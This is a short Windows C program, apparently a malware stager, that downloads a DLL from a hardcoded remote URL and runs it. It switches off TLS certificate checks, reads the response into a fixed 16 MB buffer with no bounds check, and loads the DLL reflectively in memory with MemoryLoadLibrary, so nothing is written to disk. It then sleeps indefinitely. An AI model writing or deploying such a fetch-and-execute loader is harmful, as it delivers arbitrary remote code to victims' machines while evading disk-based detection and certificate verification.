#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <stdlib.h>
#include "memorymodule.h"

#pragma comment(lib, "winhttp.lib")

#define URL L"https://asdasd.com/client.dll"

int wmain(int argc, wchar_t **argv)
{
    URL_COMPONENTS uc;
    wchar_t host[256], path[2048];
    HINTERNET s, c, r;
    unsigned char *buf;
    size_t len = 0;
    DWORD n;
    HMEMORYMODULE mod;

    uc.dwStructSize = sizeof(uc);
    uc.lpszHostName = host;
    uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path;
    uc.dwUrlPathLength = 2048;
    uc.lpszScheme = uc.dwSchemeLength = 0;

    WinHttpCrackUrl((argc > 1) ? argv[1] : URL, 0, 0, &uc);

    s = WinHttpOpen(L"", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL, NULL, 0);
    c = WinHttpConnect(s, uc.lpszHostName, uc.nPort, 0);
    r = WinHttpOpenRequest(c, L"GET", path[0] ? path : L"/", NULL, NULL, NULL,
                          (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0);

    if (uc.nScheme == INTERNET_SCHEME_HTTPS) {
        DWORD f = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
        WinHttpSetOption(r, WINHTTP_OPTION_SECURITY_FLAGS, &f, sizeof(f));
    }

    WinHttpSendRequest(r, NULL, 0, NULL, 0, 0, 0);
    WinHttpReceiveResponse(r, NULL);

    buf = (unsigned char *)malloc(16 * 1024 * 1024);
    while (WinHttpQueryDataAvailable(r, &n) && n) {
        WinHttpReadData(r, buf + len, n, &n);
        len += n;
    }

    WinHttpCloseHandle(r);
    WinHttpCloseHandle(c);
    WinHttpCloseHandle(s);

    mod = MemoryLoadLibrary(buf, len);
    free(buf);
    Sleep(INFINITE);
    MemoryFreeLibrary(mod);
    return 0;
}
